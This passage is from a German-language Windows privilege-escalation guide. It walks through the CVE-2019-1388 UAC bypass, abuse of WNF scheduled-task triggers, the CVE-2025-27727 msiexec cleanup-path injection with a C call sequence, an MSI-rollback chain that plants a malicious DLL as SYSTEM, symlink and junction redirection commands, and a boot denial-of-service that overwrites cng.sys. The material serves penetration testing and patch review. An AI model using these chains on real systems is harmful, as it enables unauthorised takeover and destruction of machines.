## <span class="translation-source-anchor" id="from-low-priv-user-to-ntauthority-system-cve-2019-1388--uac-bypass"></span>Vom Benutzer mit niedrigen Berechtigungen zu NT\AUTHORITY SYSTEM (CVE-2019-1388) / UAC-Umgehung

Wenn Sie Zugriff auf die grafische Benutzeroberfläche haben (über Konsole oder RDP) und die Benutzerkontensteuerung (UAC) aktiviert ist, können Sie in einigen Versionen von Microsoft Windows als Benutzer ohne erhöhte Berechtigungen ein Terminal oder einen anderen Prozess wie „NT\AUTHORITY SYSTEM“ ausführen.

So lassen sich mit derselben Sicherheitslücke gleichzeitig Berechtigungen ausweiten und die UAC umgehen. Außerdem muss nichts installiert werden, und die während des Vorgangs verwendete Binärdatei ist von Microsoft signiert und herausgegeben.

Zu den betroffenen Systemen gehören:

```
SERVER
======

Windows 2008r2	7601	** link OPENED AS SYSTEM **
Windows 2012r2	9600	** link OPENED AS SYSTEM **
Windows 2016	14393	** link OPENED AS SYSTEM **
Windows 2019	17763	link NOT opened


WORKSTATION
===========

Windows 7 SP1	7601	** link OPENED AS SYSTEM **
Windows 8		9200	** link OPENED AS SYSTEM **
Windows 8.1		9600	** link OPENED AS SYSTEM **
Windows 10 1511	10240	** link OPENED AS SYSTEM **
Windows 10 1607	14393	** link OPENED AS SYSTEM **
Windows 10 1703	15063	link NOT opened
Windows 10 1709	16299	link NOT opened
```

Um diese Sicherheitslücke auszunutzen, müssen Sie die folgenden Schritte ausführen:

```
1) Right click on the HHUPD.EXE file and run it as Administrator.

2) When the UAC prompt appears, select "Show more details".

3) Click "Show publisher certificate information".

4) If the system is vulnerable, when clicking on the "Issued by" URL link, the default web browser may appear.

5) Wait for the site to load completely and select "Save as" to bring up an explorer.exe window.

6) In the address path of the explorer window, enter cmd.exe, powershell.exe or any other interactive process.

7) You now will have an "NT\AUTHORITY SYSTEM" command prompt.

8) Remember to cancel setup and the UAC prompt to return to your desktop.
```

Alle erforderlichen Dateien und Informationen finden Sie im folgenden GitHub-Repository:

https://github.com/jas502n/CVE-2019-1388<sup>[[35]](#references)</sup>

## <span class="translation-source-anchor" id="from-administrator-medium-to-high-integrity-level--uac-bypass"></span>Von Administrator mit mittlerer Integritätsstufe zu hoher Integritätsstufe / UAC-Umgehung

Lesen Sie dies, um **mehr über Integritätsstufen zu erfahren**:


{{#ref}}
integrity-levels.md
{{#endref}}

Lesen Sie anschließend **diesen Text, um mehr über UAC und UAC-Umgehungen zu erfahren:**


{{#ref}}
../authentication-credentials-uac-and-efs/uac-user-account-control.md
{{#endref}}

## <span class="translation-source-anchor" id="upload-directory-junctions-into-a-served-root"></span>Verzeichnisverknüpfungen in ein bereitgestelltes Stammverzeichnis hochladen

Eine Anwendung kann ein vorhersehbares Upload-Unterverzeichnis erstellen, einen vom Aufrufer vorgegebenen Dateinamen darin speichern und die Datei anschließend verarbeiten. Kann ein Benutzer mit niedrigen Berechtigungen dieses Unterverzeichnis vor dem serverseitigen Schreibvorgang entfernen und durch eine NTFS-Verknüpfung ersetzen, kann der Schreibvorgang der Verknüpfung in ein über das Web bereitgestelltes Verzeichnis folgen. Ein dort abgelegtes Skript kann mit der Identität des Webdienstes ausgeführt werden, sofern der Server diesen Dateityp ausführt. Dies ist eine anwendungsspezifische Grenze für beliebige Schreibvorgänge; ein beschreibbares Upload-Verzeichnis oder eine vorhandene Verknüpfung allein belegt dies nicht.

Prüfen Sie die genaue Pfadbildung und den Zeitpunkt im Upload-Handler, die effektiven Rechte des Benutzers zum Löschen und Erstellen des Unterverzeichnisses, die effektiven ACLs des Ziels, ob der Schreibvorgang Reparse Points folgt und ob der Webserver Dateien in diesem Zielverzeichnis ausführt. Prüfen Sie die Prozessidentitäten des Schreibprozesses und des Webservers getrennt. Eine passive Bestandsaufnahme kann Verzeichnis-ACLs und Reparse-Metadaten anzeigen, aber weder das Verhalten des Handlers noch einen späteren Austausch gegen eine Verknüpfung feststellen. Wenn die Ausführung in einem Dienstkonto erfolgt, prüfen Sie das **tatsächliche Prozesstoken** , bevor Sie einen separaten Pfad über Tokenberechtigungen in Betracht ziehen.

## <span class="translation-source-anchor" id="wnf-triggered-privileged-scheduled-task-cleanup"></span>WNF-ausgelöste Bereinigung privilegierter geplanter Aufgaben

Eine geplante Aufgabe, deren manuelle Ausführung verweigert wird, kann dennoch einen nicht privilegierten Auslöser offenlegen. Überprüfen Sie bei der Auditierung einer privilegierten Aufgabe deren XML und untersuchen Sie **alle** Trigger sowie die Aufgaben-DACL, den Prinzipal und die Aktion. Insbesondere benennt ein `WnfStateChangeTrigger` einen Zustand der Windows Notification Facility (WNF); wenn dieser sicherbare Zustand dem aktuellen Benutzer das Veröffentlichen einer Aktualisierung erlaubt, kann der Benutzer die Aufgabe trotz `<AllowStartOnDemand>false</AllowStartOnDemand>`<sup>[[43]](#references)</sup> indirekt unter der konfigurierten Identität starten.

Beispielsweise lief die Recall-Aufgabe `\Microsoft\Windows\WindowsAI\Recall\PolicyConfiguration` als SYSTEM, akzeptierte Aktualisierungen des WNF-Zustands `7508BCA32C079E41` durch einen Standardbenutzer und untersuchte anschließend `%LOCALAPPDATA%\CoreAIPlatform.00\UKP\{GUID}`, selbst wenn Recall deaktiviert war.<sup>[[43]](#references)</sup>

```powershell
schtasks /query /tn "<TASK>" /xml > task.xml
Select-String -Path .\task.xml -Pattern 'WnfStateChangeTrigger|StateName|UserId|ClassId|AllowStartOnDemand'
```

Um die Erreichbarkeit zu testen, lösen Sie `ZwUpdateWnfStateData` aus `ntdll.dll` auf, übermitteln Sie eine leere Aktualisierung für den acht Byte langen Zustandsnamen und gleichen Sie den Rückgabestatus mit den Daten zum letzten Lauf der Aufgabe oder der Procmon-Aktivität ab. Die folgende reduzierte Testsequenz verwendet die Bytefolge aus dem Recall-Aufgabenbeispiel; ersetzen Sie sie durch die für die zu testende Aufgabe exportierten Bytes.<sup>[[43]](#references)</sup>

```c
#include <windows.h>
#include <winternl.h>
typedef NTSTATUS (WINAPI *UpdateWnf)(PVOID,PVOID,ULONG,PVOID,PVOID,PVOID,ULONG);
int main(void) {
    unsigned char stateName[8] = {0x75,0x08,0xBC,0xA3,0x2C,0x07,0x9e,0x41};
    HMODULE ntdll = LoadLibraryW(L"ntdll.dll");
    UpdateWnf update = (UpdateWnf)GetProcAddress(ntdll, "ZwUpdateWnfStateData");
    if (!update) return 1;
    return update(stateName, NULL, 0, NULL, NULL, NULL, 0) < 0;
}
```

### <span class="translation-source-anchor" id="turning-recursive-cleanup-into-privileged-deletion"></span>Rekursive Bereinigung in privilegiertes Löschen verwandeln

Die entscheidende Grundlage ist nicht allein der Trigger, sondern eine privilegierte Bereinigungsroutine, die ein vom Angreifer kontrolliertes Verzeichnis akzeptiert. Verfolgen Sie den Vorgang von der Auflistung bis zur abschließenden Änderung: Profil-/Sitzungserkennung, per Platzhalter ausgewählte untergeordnete Elemente, `SHCreateItemFromParsingName` und `IFileOperation::DeleteItem` sind starke Hinweise darauf, dass ein zuvor geprüfter Pfad später rekursiv durchlaufen wird. Wenn Nachfahren nicht relativ zu vertrauenswürdigen Verzeichnishandles geöffnet und vor dem Löschen validiert werden, kann ein Angreifer die Pfadauflösung zwischen Auflistung und Verwendung ändern.<sup>[[43]](#references)</sup>

Kombinieren Sie den WNF-Trigger mit der unten beschriebenen [Oplock-, Junction- und Object-Manager-Symlink-Substitution](#from-folder-contents-delete-to-system-eop): Der Oplock hält die Bereinigungsroutine an, nachdem sie das legitime untergeordnete Element ausgewählt hat, während der beschreibbare übergeordnete Pfad ersetzt wird, sodass das fortgesetzte privilegierte Löschen über `\RPC Control` zum geschützten Ziel aufgelöst wird. In der Recall-Angriffskette führte dies zum Löschen von `C:\Config.Msi` durch SYSTEM, das für die dokumentierte MSI-Rollback-Technik erforderlich war.<sup>[[31]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="nested-descendants-bypass-shallow-reparse-point-fixes"></span>Verschachtelte Nachfahren umgehen oberflächliche Reparse-Point-Korrekturen

Nur das vom Angreifer kontrollierte Stammverzeichnis und sein unmittelbares untergeordnetes Element zu validieren, sichert kein rekursives pfadbasiertes Löschen ab. Lassen Sie diese geprüften Objekte unverändert und verlagern Sie die Junction-/Oplock-Substitution in ein zusätzliches untergeordnetes Element darunter; `IFileOperation::DeleteItem` erreicht schließlich den nicht validierten Nachfahren und folgt dessen neuem Ziel. CVE-2026-20941 entstand genau durch diese Art unvollständiger Korrektur: Der erste Recall-Patch validierte `UKP` und das GUID-förmige Verzeichnis, behielt aber den alten rekursiven Löschvorgang bei.<sup>[[43]](#references)</sup>

Das sichere Muster besteht darin, **jeden Nachfahren** relativ zu einem bereits vertrauenswürdigen Verzeichnishandle zu öffnen, den endgültig aufgelösten Pfad/das endgültige Objekt abzurufen und zu überprüfen und den Löschstatus auf dieses verifizierte Handle anzuwenden. Validieren Sie kein Präfix, um anschließend wieder zum rekursiven pfadbasierten Löschen zurückzukehren. Überprüfen Sie bei der Patch-Prüfung auch die Strukturen an der tatsächlichen Aufrufstelle: In diesem Fall zeigte die Laufzeitprüfung von `OBJECT_ATTRIBUTES` bei `NtCreateFile` ein nicht-null `RootDirectory` und einen relativen Namen `{GUID}\\secure_file.lock`, womit irreführende Decompiler-Ausgaben widerlegt wurden, die eine zweite `FILE_DELETE_ON_CLOSE`-Methode nahelegten.<sup>[[43]](#references)</sup>

## <span class="translation-source-anchor" id="from-arbitrary-folder-deletemoverename-to-system-eop"></span>Vom beliebigen Löschen/Verschieben/Umbenennen eines Ordners zur SYSTEM-Rechteausweitung

Die Technik wird [**in diesem Blogbeitrag**](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks) mit einem Exploit-Code [**hier verfügbar**](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs).<sup>[[31]](#references)[[32]](#references)</sup>

Der Angriff besteht im Wesentlichen darin, die Rollback-Funktion von Windows Installer auszunutzen, um während der Deinstallation legitime Dateien durch bösartige zu ersetzen. Dazu muss der Angreifer einen **bösartigen MSI-Installer** erstellen, mit dem der Ordner `C:\Config.Msi` gekapert wird, der später von Windows Installer zum Speichern von Rollback-Dateien während der Deinstallation anderer MSI-Pakete verwendet wird. Dabei werden die Rollback-Dateien so verändert, dass sie die schädliche Payload enthalten.

### <span class="translation-source-anchor" id="windows-installer-com-cleanup-path-injection-cve-2025-27727"></span>Windows Installer: Einschleusen eines Bereinigungspfads über COM (CVE-2025-27727)

Ein Client mit niedrigen Berechtigungen kann über das COM-Objekt `CMsiConfigurationManager` (CLSID/IID `{000C101C-0000-0000-C000-000000000046}`) den SYSTEM-Dienst `msiexec.exe` erreichen. Beim Reverse Engineering wurden die relevanten Aufrufe von `IMsiServer` als `MsiBeginTransactionW` am vtable-Offset `0xA0`, `SetEEUIDirectoryAndFilter` bei `0xC8` und `CleanupTempPackages` bei `0x50` identifiziert. Diese Namen und Offsets wurden durch Reverse Engineering ermittelt und können je nach Build variieren.<sup>[[41]](#references)</sup>

Bei einem Benutzer ohne Administratorrechte führt `SetEEUIDirectoryAndFilter` den Aufrufer nur während des Öffnens des angegebenen Pfads mit `DELETE`, `FILE_FLAG_BACKUP_SEMANTICS` und `FILE_FLAG_OPEN_REPARSE_POINT` im Impersonation-Kontext aus. Dies belegt, dass der Aufrufer das Verzeichnis löschen kann und verhindert, dass einem Reparse Point gefolgt wird. Es **belegt jedoch nicht** , dass das geprüfte Dateiobjekt für die spätere Bereinigung verwendet wird oder dass Windows Installer es erstellt hat.<sup>[[41]](#references)</sup>

Nach `MsiBeginTransactionW` plant `SetEEUIDirectoryAndFilter` den Pfad unabhängig vom Filterargument des Aufrufers als Ordner ein. Der Dienst schreibt einen benannten Wert vom Typ `REG_DWORD` unter `HKLM\Software\Microsoft\Windows\CurrentVersion\Installer\TempPackages`: Der Wertname ist der vom Aufrufer kontrollierte Pfad, und die Daten `0x00000002` kennzeichnen den Eintrag als Ordner. Anschließend wechselt `CleanupTempPackages(NULL, FALSE)` direkt in die Bereinigungsroutine. Der mit erhöhten Berechtigungen laufende Worker durchläuft die Registrierungswerte und übergibt Ordner-Einträge ohne Prüfung ihrer Pfadherkunft an `FDeleteFolder`, das sie rekursiv löscht. Wenn das normale Entfernen fehlschlägt, ruft der Code außerdem `LockdownPath` auf, löscht die Dateiattribute und versucht es erneut.<sup>[[41]](#references)</sup>

Die aus `msi.dll` rekonstruierte minimale Aufrufsequenz lautet:<sup>[[41]](#references)</sup>

```c
CreateDirectoryW(L"C:\\Config.Msi", NULL);
HANDLE hDir = CreateFileW(L"C:\\Config.Msi",
    GENERIC_READ | WRITE_DAC | READ_CONTROL | DELETE,
    FILE_SHARE_READ, NULL, OPEN_EXISTING,
    FILE_FLAG_BACKUP_SEMANTICS, NULL);
CMsiConfigurationManager *server = CreateMsiServer();
server->MsiBeginTransactionW(L"PoC", 0, hWnd, &hTransaction);
server->SetEEUIDirectoryAndFilter(L"C:\\Config.Msi", 0);
server->CleanupTempPackages(NULL, FALSE);
```

Der nützliche Primitive besteht in der Wiederverwendung des Pfads und nicht in einer Umleitung durch eine Junction. Einen vom Angreifer erstellten `C:\Config.Msi`-Ordner registrieren, ihn entfernen und Windows Installer später denselben Pfad mit geschützten Rollback-Daten erneut erstellen lassen. Die Bereinigung vertraut dem veralteten Namen `TempPackages` und löscht das neue Verzeichnis als SYSTEM. Damit wird die vorgesehene Schutzmaßnahme durch `FILE_FLAG_OPEN_REPARSE_POINT` und die Abwehr von Umleitungen umgangen, da kein Reparse Point erforderlich ist.<sup>[[41]](#references)</sup>

Dieser Lösch-Primitive fügt sich in die unten beschriebene Rollback-Kette ein: Den separaten Eintrag `Installer\Folders` beibehalten, den geschützten Ordner `C:\Config.Msi` löschen, ihn mit einer NULL-DACL neu erstellen und ein Handle mit `WRITE_DAC`-Berechtigung behalten, bevor der Installer die DACL verschärft. Mit dem zuvor geöffneten Handle lässt sich über `NtSetSecurityObject` eine permissive DACL wiederherstellen. Danach kann die erzeugte `.rbs` ersetzt werden, bevor das Rollback fortgesetzt wird.<sup>[[41]](#references)</sup>

Microsoft hat diesen Pfad behoben, indem `CMsiTransaction::SetEEUIDirectoryAndFilter` daran gehindert wird, `ScheduleFileOrFolderDelete` aufzurufen, wenn das neue Feature-Gate aktiviert ist. Der COM-Aufruf kann weiterhin erfolgreich zurückkehren, fügt den vom Angreifer kontrollierten Pfad aber nicht mehr in `TempPackages` ein. Installieren Sie die Windows-Sicherheitsupdates vom April 2025, statt eine erfolgreiche Rückgabe der Methode als Patch-Test zu verwenden.<sup>[[41]](#references)[[42]](#references)</sup>

Die zusammengefasste Technik sieht folgendermaßen aus:

1. **Phase 1 – Vorbereitung der Übernahme ( `C:\Config.Msi` leer lassen)**

- Schritt 1: MSI installieren
    - Erstellen Sie eine `.msi`-Datei, die eine harmlose Datei (z. B. `dummy.txt`) in einem beschreibbaren Ordner (`TARGETDIR`) installiert.
    - Kennzeichnen Sie das Installationsprogramm als **„UAC-konform“**, damit ein **Benutzer ohne Administratorrechte** es ausführen kann.
    - Lassen Sie nach der Installation ein **Handle** für die Datei geöffnet.

- Schritt 2: Deinstallation starten
    - Deinstallieren Sie dieselbe `.msi`-Datei.
    - Der Deinstallationsvorgang beginnt, Dateien nach `C:\Config.Msi` zu verschieben und sie in `.rbf`-Dateien umzubenennen (Rollback-Sicherungen).
    - **Überprüfen Sie das geöffnete Datei-Handle** mithilfe von `GetFinalPathNameByHandle`, um zu erkennen, wann die Datei zu `C:\Config.Msi\<random>.rbf` wird.

- Schritt 3: Benutzerdefinierte Synchronisierung
    - Die `.msi`-Datei enthält eine **benutzerdefinierte Deinstallationsaktion (`SyncOnRbfWritten`)** , die:
        - signalisiert, wenn `.rbf` geschrieben wurde.
        - Anschließend **wartet** sie auf ein weiteres Ereignis, bevor sie mit der Deinstallation fortfährt.

- Schritt 4: Löschen von `.rbf` verhindern
    - Öffnen Sie nach der Signalisierung die Datei **`.rbf`** ohne `FILE_SHARE_DELETE` — dadurch **wird verhindert, dass sie gelöscht wird**.
    - Dann **signalisieren Sie zurück** , damit die Deinstallation abgeschlossen werden kann.
    - Windows Installer kann die Datei `.rbf` nicht löschen. Da nicht alle Inhalte gelöscht werden können, wird **`C:\Config.Msi` nicht entfernt**.

- Schritt 5: `.rbf` manuell löschen
    - Sie (der Angreifer) löschen die Datei `.rbf` manuell.
    - Nun ist **`C:\Config.Msi` leer** und kann übernommen werden.

> Lösen Sie nun die **Sicherheitslücke zum Löschen beliebiger Ordner auf SYSTEM-Ebene** aus, um `C:\Config.Msi` zu löschen.

2. **Phase 2 – Rollback-Skripte durch schädliche Skripte ersetzen**

- Schritt 6: `C:\Config.Msi` mit schwachen ACLs neu erstellen
    - Erstellen Sie den Ordner `C:\Config.Msi` selbst neu.
    - **Schwache DACLs** (z. B. Everyone:F) festlegen und **ein Handle offen halten** mit `WRITE_DAC`.

- Schritt 7: Eine weitere Installation ausführen
    - Die `.msi` erneut installieren, mit:
        - `TARGETDIR`: Beschreibbarer Speicherort.
        - `ERROROUT`: Eine Variable, die einen erzwungenen Fehler auslöst.
    - Diese Installation wird verwendet, um erneut ein **Rollback** auszulösen, bei dem `.rbs` und `.rbf` gelesen werden.

- Schritt 8: Auf `.rbs` überwachen
    - Mit `ReadDirectoryChangesW` `C:\Config.Msi` überwachen, bis eine neue `.rbs` erscheint.
    - Den Dateinamen erfassen.

- Schritt 9: Vor dem Rollback synchronisieren
    - Die `.msi` enthält eine **benutzerdefinierte Installationsaktion (`SyncBeforeRollback`)** , die:
        - Ein Ereignis signalisiert, wenn die `.rbs` erstellt wurde.
        - Dann **wartet** , bevor sie fortfährt.

- Schritt 10: Schwache ACL erneut anwenden
    - Nach Empfang des Ereignisses `.rbs created`:
        - Der Windows Installer **wendet starke ACLs erneut an** auf `C:\Config.Msi`.
        - Da du aber weiterhin ein Handle mit `WRITE_DAC` hast, kannst du erneut **schwache ACLs anwenden** .

> ACLs werden **nur beim Öffnen eines Handles durchgesetzt**, daher kannst du weiterhin in den Ordner schreiben.

- Schritt 11: Gefälschte `.rbs` und `.rbf` ablegen
    - Die `.rbs`-Datei mit einem **gefälschten Rollback-Skript** überschreiben, das Windows anweist:
        - Deine `.rbf`-Datei (bösartige DLL) an einem **privilegierten Speicherort** wiederherstellen (z. B. `C:\Program Files\Common Files\microsoft shared\ink\HID.DLL`).
    - Deine gefälschte `.rbf` ablegen, die eine **bösartige DLL-Nutzlast auf SYSTEM-Ebene** enthält.

- Schritt 12: Das Rollback auslösen
    - Das Synchronisierungsereignis signalisieren, damit das Installationsprogramm fortfährt.
    - Eine **benutzerdefinierte Aktion vom Typ 19 (`ErrorOut`)** ist so konfiguriert, dass sie die Installation zu einem bekannten Zeitpunkt **absichtlich fehlschlagen lässt** .
    - Dadurch wird **ein Rollback eingeleitet**.

- Schritt 13: SYSTEM installiert Ihre DLL
    - Windows-Installer:
        - Liest Ihre schädliche `.rbs`.
        - Kopiert Ihre `.rbf`-DLL an den Zielort.
    - Sie haben nun Ihre **schädliche DLL in einem von SYSTEM geladenen Pfad**.

- Letzter Schritt: SYSTEM-Code ausführen
    - Führen Sie eine vertrauenswürdige **automatisch erhöhte Binärdatei** aus (z. B. `osk.exe`), die die von Ihnen manipulierte DLL lädt.
    - **Voilà**: Ihr Code wird **als SYSTEM** ausgeführt.


### <span class="translation-source-anchor" id="from-arbitrary-file-deletemoverename-to-system-eop"></span>Von beliebigem Löschen/Verschieben/Umbenennen von Dateien zu SYSTEM-EoP

Die zentrale MSI-Rollback-Technik (die vorherige) setzt voraus, dass Sie einen **ganzen Ordner** löschen können (z. B. `C:\Config.Msi`). Doch was, wenn Ihre Schwachstelle nur **das beliebige Löschen von Dateien** erlaubt?

Sie könnten **NTFS-Interna** ausnutzen: Jeder Ordner verfügt über einen verborgenen alternativen Datenstrom namens:

```
C:\SomeFolder::$INDEX_ALLOCATION
```

Dieser Datenstrom speichert die **Indexmetadaten** des Ordners.

Wenn Sie also den **`::$INDEX_ALLOCATION`-Datenstrom eines Ordners löschen** , entfernt NTFS **den gesamten Ordner** aus dem Dateisystem.

Das können Sie mit standardmäßigen Datei-Lösch-APIs tun, zum Beispiel:
```c
DeleteFileW(L"C:\\Config.Msi::$INDEX_ALLOCATION");
```

> Obwohl Sie eine API zum Löschen einer *Datei* aufrufen, **wird der Ordner selbst gelöscht**.

### <span class="translation-source-anchor" id="from-folder-contents-delete-to-system-eop"></span>Vom Löschen von Ordnerinhalten zu SYSTEM-EoP
Was, wenn Ihre Primitive es Ihnen nicht erlaubt, beliebige Dateien/Ordner zu löschen, aber **das Löschen des Inhalts eines vom Angreifer kontrollierten Ordners erlaubt**?

1. Schritt 1: Einen Köderordner und eine Köderdatei erstellen
- Erstellen Sie: `C:\temp\folder1`
- Darin: `C:\temp\folder1\file1.txt`

2. Schritt 2: Eine **Oplock-Sperre** für `file1.txt` setzen
- Die Oplock-Sperre **hält die Ausführung an** , wenn ein privilegierter Prozess versucht, `file1.txt` zu löschen.

```c
// pseudo-code
RequestOplock("C:\\temp\\folder1\\file1.txt");
WaitForDeleteToTriggerOplock();
```

3. Schritt 3: SYSTEM-Prozess auslösen (z. B. `SilentCleanup`)
- Dieser Prozess durchsucht Ordner (z. B. `%TEMP%`) und versucht, deren Inhalte zu löschen.
- Wenn er `file1.txt` erreicht, wird die **Oplock-Sperre ausgelöst** und die Kontrolle an deinen Callback übergeben.

4. Schritt 4: Im Oplock-Callback – das Löschen umleiten

- Option A: `file1.txt` an einen anderen Ort verschieben
    - Dadurch wird `folder1` geleert, ohne die Oplock-Sperre aufzuheben.
    - Lösche `file1.txt` nicht direkt – dadurch würde die Oplock-Sperre vorzeitig aufgehoben.

- Option B: `folder1` in einen **Junction** umwandeln:

```bash
# folder1 is now a junction to \RPC Control (non-filesystem namespace)
mklink /J C:\temp\folder1 \\?\GLOBALROOT\RPC Control
```

- Option C: Einen **Symlink** in `\RPC Control` erstellen:
```bash
# Make file1.txt point to a sensitive folder stream
CreateSymlink("\\RPC Control\\file1.txt", "C:\\Config.Msi::$INDEX_ALLOCATION")
```

> Dadurch wird der interne NTFS-Datenstrom angesprochen, in dem die Ordner-Metadaten gespeichert sind – wenn man ihn löscht, wird der Ordner gelöscht.

5. Schritt 5: Oplock-Sperre aufheben
- Der SYSTEM-Prozess wird fortgesetzt und versucht, `file1.txt` zu löschen.
- Doch aufgrund des Junctions und des Symlinks löscht er jetzt tatsächlich:
```
C:\Config.Msi::$INDEX_ALLOCATION
```

**Ergebnis**: `C:\Config.Msi` wird von SYSTEM gelöscht.

### <span class="translation-source-anchor" id="from-arbitrary-folder-create-to-permanent-dos"></span>Von der Erstellung beliebiger Ordner zum permanenten DoS

Nutze eine Primitive aus, mit der du **als SYSTEM/Admin beliebige Ordner erstellen** kannst – selbst wenn **du keine Dateien schreiben** oder **schwache Berechtigungen festlegen** kannst.

Erstelle einen **Ordner** (keine Datei) mit dem Namen eines **kritischen Windows-Treibers**, z. B.:
```
C:\Windows\System32\cng.sys
```

- Dieser Pfad entspricht normalerweise dem Kernelmodustreiber `cng.sys`.
- Wenn du ihn **vorab als Ordner erstellst**, kann Windows beim Start den eigentlichen Treiber nicht laden.
- Anschließend versucht Windows, `cng.sys` beim Start zu laden.
- Es erkennt den Ordner, **kann den eigentlichen Treiber nicht auflösen** und **stürzt ab oder bricht den Startvorgang ab**.
- Es gibt **keinen Fallback** und **keine Wiederherstellung** ohne externe Maßnahmen (z. B. Startreparatur oder Festplattenzugriff).

### <span class="translation-source-anchor" id="from-privileged-logbackup-paths--om-symlinks-to-arbitrary-file-overwrite--boot-dos"></span>Von privilegierten Protokoll-/Sicherungspfaden und OM-Symlinks zum Überschreiben beliebiger Dateien bzw. zum Start-DoS

Wenn ein **privilegierter Dienst** Protokolle/Exporte in einen Pfad schreibt, der aus einer **beschreibbaren Konfiguration** ausgelesen wird, leite diesen Pfad mit **Object-Manager-Symlinks und NTFS-Bereitstellungspunkten** um, um aus dem privilegierten Schreibvorgang ein beliebiges Überschreiben zu machen (auch **ohne** SeCreateSymbolicLinkPrivilege).<sup>[[15]](#references)</sup>

**Anforderungen**
- Die Konfigurationsdatei, in der der Zielpfad gespeichert ist, ist für den Angreifer beschreibbar (z. B. `%ProgramData%\...\.ini`).
- Möglichkeit, einen Bereitstellungspunkt für `\RPC Control` und einen OM-Datei-Symlink zu erstellen (James Forshaws [symboliclink-testing-tools](https://github.com/googleprojectzero/symboliclink-testing-tools)).<sup>[[16]](#references)[[17]](#references)</sup>
- Ein privilegierter Vorgang, der in diesen Pfad schreibt (Protokoll, Export, Bericht).

**Beispielkette**
1. Konfiguration auslesen, um das Ziel des privilegierten Protokolls zu ermitteln, z. B. `SMSLogFile=C:\users\iconics_user\AppData\Local\Temp\logs\log.txt` in `C:\ProgramData\ICONICS\IcoSetup64.ini`.
2. Pfad ohne Administratorrechte umleiten:
```cmd
mkdir C:\users\iconics_user\AppData\Local\Temp\logs
CreateMountPoint C:\users\iconics_user\AppData\Local\Temp\logs \RPC Control
CreateSymlink "\\RPC Control\\log.txt" "\\??\\C:\\Windows\\System32\\cng.sys"
```
3. Warten, bis die privilegierte Komponente das Protokoll schreibt (z. B. löst ein Administrator „Test-SMS senden“ aus). Der Schreibvorgang landet nun in `C:\Windows\System32\cng.sys`.
4. Das überschriebene Ziel mit einem Hex-/PE-Parser prüfen, um die Beschädigung zu bestätigen; ein Neustart zwingt Windows, den manipulierten Treiberpfad zu laden → **DoS durch Bootschleife**. Dies lässt sich auch auf jede geschützte Datei übertragen, die ein privilegierter Dienst zum Schreiben öffnet.

> `cng.sys` wird normalerweise aus `C:\Windows\System32\drivers\cng.sys` geladen. Existiert jedoch eine Kopie in `C:\Windows\System32\cng.sys`, kann diese zuerst geladen werden und dient dadurch als zuverlässiges DoS-Ziel für beschädigte Daten.



## <span class="translation-source-anchor" id="from-high-integrity-to-system"></span>**Von hoher Integrität zu SYSTEM**

### <span class="translation-source-anchor" id="new-service"></span>**Neuer Dienst**

Wenn bereits ein Prozess mit hoher Integrität ausgeführt wird, kann der **Weg zu SYSTEM** einfach sein: **Erstellen und Ausführen eines neuen Dienstes**:

```
sc create newservicename binPath= "C:\windows\system32\notepad.exe"
sc start newservicename
```

> [!TIP]
> Achte beim Erstellen einer Dienst-Binärdatei darauf, dass sie ein gültiger Dienst ist oder die erforderlichen Aktionen schnell ausführt, da sie nach 20 Sekunden beendet wird, wenn sie kein gültiger Dienst ist.

### AlwaysInstallElevated

In einem Prozess mit hoher Integrität könntest du versuchen, die **Registrierungseinträge für AlwaysInstallElevated zu aktivieren** und eine Reverse Shell mithilfe eines _**.msi**_ -Wrappers zu **installieren** .\
[Weitere Informationen zu den betreffenden Registrierungsschlüsseln und zur Installation eines _.msi_ -Pakets findest du hier.](#alwaysinstallelevated)

### <span class="translation-source-anchor" id="high--seimpersonate-privilege-to-system"></span>Hohe Integrität + SeImpersonate-Recht zu SYSTEM

**Du kannst den Code** [**hier finden**](seimpersonate-from-high-to-system.md).

### <span class="translation-source-anchor" id="from-sedebug--seimpersonate-to-full-token-privileges"></span>Von SeDebug + SeImpersonate zu vollständigen Token-Rechten

Wenn du über diese Token-Rechte verfügst (wahrscheinlich findest du sie in einem Prozess mit bereits hoher Integrität), kannst du mit dem SeDebug-Recht **fast jeden Prozess öffnen** (ausgenommen geschützte Prozesse), **das Token kopieren** und mit diesem Token einen **beliebigen Prozess erstellen**.\
Bei dieser Technik wird normalerweise **ein beliebiger Prozess ausgewählt, der als SYSTEM mit allen Token-Rechten ausgeführt wird** (_ja, du kannst SYSTEM-Prozesse finden, die nicht über alle Token-Rechte verfügen_).\
**Du findest ein** [**Beispiel für Code, der die vorgeschlagene Technik ausführt, hier**](sedebug-+-seimpersonate-copy-token.md).

### <span class="translation-source-anchor" id="named-pipes"></span>**Benannte Pipes**

Diese Technik wird von Meterpreter verwendet, um die Berechtigungen in `getsystem` zu erhöhen. Die Technik besteht darin, **eine Pipe zu erstellen und anschließend einen Dienst zu erstellen bzw. zu missbrauchen, um in diese Pipe zu schreiben**. Anschließend kann der **Server** , der die Pipe mit dem Privileg **`SeImpersonate`** erstellt hat, **das Token des Pipe-Clients** (des Dienstes) übernehmen und so SYSTEM-Berechtigungen erhalten.\
Wenn Sie [**mehr über benannte Pipes erfahren möchten, lesen Sie dies**](#named-pipe-client-impersonation).\
Wenn Sie ein Beispiel dazu lesen möchten, [**wie man mithilfe benannter Pipes von hoher Integrität zu System wechselt, lesen Sie dies**](from-high-integrity-to-system-with-name-pipes.md).

### DLL-Hijacking

Wenn es Ihnen gelingt, eine **DLL zu hijacken** , die von einem als **ausgeführt** en **Prozess** mit **SYSTEM** -Berechtigungen geladen wird, können Sie beliebigen Code mit diesen Berechtigungen ausführen. Daher eignet sich DLL-Hijacking auch für diese Art der Rechteausweitung. Außerdem ist es **von einem Prozess mit hoher Integrität aus viel einfacher zu erreichen** , da dieser **Schreibberechtigungen** für die Ordner hat, aus denen DLLs geladen werden.\
**Du kannst** [**hier mehr über DLL-Hijacking erfahren**](dll-hijacking/index.html).

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Vom Administrator oder Network Service zu System**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>Von LOCAL SERVICE oder NETWORK SERVICE zu vollständigen Berechtigungen

